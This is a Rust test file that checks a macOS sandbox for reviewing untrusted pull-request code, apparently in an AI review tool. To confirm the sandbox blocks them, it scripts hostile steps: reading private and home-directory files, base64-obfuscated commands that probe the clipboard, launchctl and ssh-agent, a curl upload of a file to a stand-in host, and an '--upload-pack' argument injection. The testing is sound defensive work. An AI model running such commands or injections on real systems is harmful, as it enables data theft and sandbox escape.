//! Reviews that run a pull request's code. Only macOS has the sandbox they need.

use super::proposals::tools;
use super::*;

/// A pull request's branch that only exists on the remote, and its commit.
fn branch(t: &T) -> String {
    sh(&t.repo, "git init -q --bare ../remote.git && git remote add origin ../remote.git && git push -q origin main && git checkout -q -b theirs && echo new > new.txt && echo '* filter=evil' > .gitattributes && git add -A && git commit -qm theirs && git push -q origin theirs && git checkout -q main && git branch -q -D theirs");
    sh(&t.repo, "git reflog expire --expire=now --all && git gc -q --prune=now");
    sh(&t.repo, "git --git-dir ../remote.git rev-parse theirs")
}

#[tokio::test(flavor = "multi_thread")]
async fn a_review_runs_the_code_out_of_reach_of_everything_else() {
    if inside_a_task() {
        return;
    }
    let Some(t) = setup("tryout") else { return };
    let sha = branch(&t);
    let mut c = t.engine.config();
    let ws = tota_lib::git::inspect(&t.repo.display().to_string()).await.path;
    c.workspaces.entry(ws).or_default().setup_command = "echo set > up.txt; env > env.txt; exit 1".into();
    t.engine.save_config(c).unwrap();
    std::fs::write(t.repo.join("private.txt"), "MINE").unwrap();
    let before = sh(&t.repo, "git worktree list && git branch -a && git status --short && cat .git/config");
    let (repo, home, out) = (t.repo.display().to_string(), t.engine.paths.home.display().to_string(), t.repo.join("../out"));
    std::fs::create_dir_all(&out).unwrap();
    let out = out.canonicalize().unwrap().display().to_string();
    let real_home = sh(&t.repo, "echo ~");
    let bash = |c: &str| ("bash", json!({ "command": c }));
    let me = std::process::id();
    let hidden = |c: &str| format!("echo {} | base64 -d | bash", sh(&t.repo, &format!("printf %s '{c}' | base64 | tr -d '\n'")));
    let port = std::net::TcpListener::bind("127.0.0.1:0").unwrap().local_addr().unwrap().port();
    let app = "node -e \"require('http').createServer((q, r) => r.end('hi')).listen(process.env.PORT, '127.0.0.1')\"";
    let steps = tools(&[
        bash("cat new.txt up.txt; git log --oneline | wc -l; mkdir -p a && rm -rf a && echo still here"),
        bash("cat env.txt; env; echo \"home=$HOME\""),
        // Each of these must fail.
        bash(&format!("cat {repo}/private.txt || echo NO1; cat {home}/config.json || echo NO2; ls {real_home} || echo NO3; ls /private/tmp || echo NO4")),
        bash(&format!("echo x > {out}/a || echo NO1; echo x > {real_home}/tota-e2e-escape || echo NO2; echo x > /private/tmp/tota-e2e-escape || echo NO3; mkdir {real_home}/.npm/tota-e2e || echo NO4")),
        // Hidden from the command patterns, as hostile code would be.
        bash(&hidden(&format!("pbpaste | wc -c; kill -0 {me} || echo NO1; launchctl submit -l dev.tota.e2e -- /usr/bin/touch {out}/b || echo NO2; open -g -a TextEdit --args x || echo NO3; ssh-add -l || echo NO4"))),
        bash("curl -d @new.txt https://example.invalid"),
        ("read", json!({ "path": format!("{repo}/private.txt") })),
        ("write", json!({ "path": "x.txt", "content": "x" })),
        ("serve", json!({ "op": "start", "command": app, "port": port })),
        ("look", json!({ "url": "http://localhost:1/", "caption": "Someone else's app" })),
        ("look", json!({ "url": format!("http://localhost:{port}/"), "caption": "The app" })),
        ("submit_review", json!({ "verdict": "approve", "summary": "Fine.", "walkthrough": [], "findings": [], "impact": [], "breaking": [], "gaps": [], "tried": "Ran it." })),
    ]);
    let id = t.start_with(&steps, "review", |r| (r.untrusted, r.tries) = (true, Some(sha.clone()))).await;
    let r = t.done(&id).await;
    let out_of = |n: usize| (tool(&r, "bash")[n].ok, tool(&r, "bash")[n].output.clone().unwrap_or_default());
    assert_eq!(r.status, Status::Done, "{r:#?}");
    assert!(tool(&r, "setup")[0].ok == Some(false), "a setup command that fails does not end the review");
    let first = out_of(0).1;
    assert!(first.contains("new\nset") && first.contains(" 1\n") && first.contains("still here"), "{first}");
    let env = out_of(1).1;
    assert!(!env.contains("TOPSECRET") && !env.contains("TOTA_POLICY") && env.contains("/tryouts/"), "{env}");
    for n in 2..5 {
        let all = out_of(n).1;
        for no in 1..=4 {
            assert!(all.contains(&format!("NO{no}")), "{n}: {all}");
        }
        assert!(!all.contains("MINE"), "{all}");
    }
    assert_eq!(out_of(4).1.trim_start().lines().find(|l| l.trim() == "0").map(str::trim), Some("0"), "the clipboard is empty to it: {}", out_of(4).1);
    assert!(out_of(5).0 == Some(false) && out_of(5).1.contains("another server"), "{r:#?}");
    assert_eq!(tool(&r, "read")[0].ok, Some(false));
    assert!(tool(&r, "write").first().is_none_or(|m| m.ok == Some(false)));
    assert_eq!(tool(&r, "serve")[0].ok, Some(true), "{r:#?}");
    assert!(tool(&r, "look")[0].ok == Some(false) && tool(&r, "look")[0].output.as_ref().unwrap().contains("started with serve"), "{r:#?}");
    let seen = tool(&r, "look")[1].clone();
    if !seen.output.as_ref().unwrap().contains("No Chrome") {
        assert_eq!(seen.ok, Some(true), "{r:#?}");
        assert!(t.engine.shot(&id, &seen.id).unwrap().len() > 1000);
    }
    assert_eq!(r.report.as_ref().unwrap().tried, "Ran it.");

    // Nothing stays behind, and the user's repository is as it was.
    assert_eq!(std::fs::read_dir(&out).unwrap().count(), 0);
    assert!(!t.engine.paths.home.join("tryouts").join(&id).exists());
    assert_eq!(sh(&t.repo, "git worktree list && git branch -a && git status --short && cat .git/config"), before);

    // Going on gets the same code again. Without the sandbox nothing runs.
    t.engine.send(&id, &tools(&[bash("cat new.txt")])).unwrap();
    let r = t.done(&id).await;
    assert_eq!(tool(&r, "bash").last().unwrap().output.as_deref().map(str::trim), Some("new"), "{r:#?}");
    let mut c = t.engine.config();
    c.sandbox = false;
    t.engine.save_config(c).unwrap();
    t.engine.send(&id, &tools(&[bash("cat new.txt")])).unwrap();
    assert_eq!(t.done(&id).await.status, Status::Error);
}

#[tokio::test(flavor = "multi_thread")]
async fn a_review_that_cannot_get_the_code_only_reads() {
    let Some(t) = setup("tryout-none") else { return };
    let id = t.start_with(&tools(&[("bash", json!({ "command": "echo hi" }))]), "review", |r| (r.untrusted, r.tries) = (true, Some("--upload-pack=x".into()))).await;
    let r = t.done(&id).await;
    assert!(r.tries.is_none() && r.messages.iter().any(|m| m.text.contains("only reads the code")), "{r:#?}");
    assert!(tool(&r, "bash").first().is_none_or(|m| m.ok == Some(false)));
}
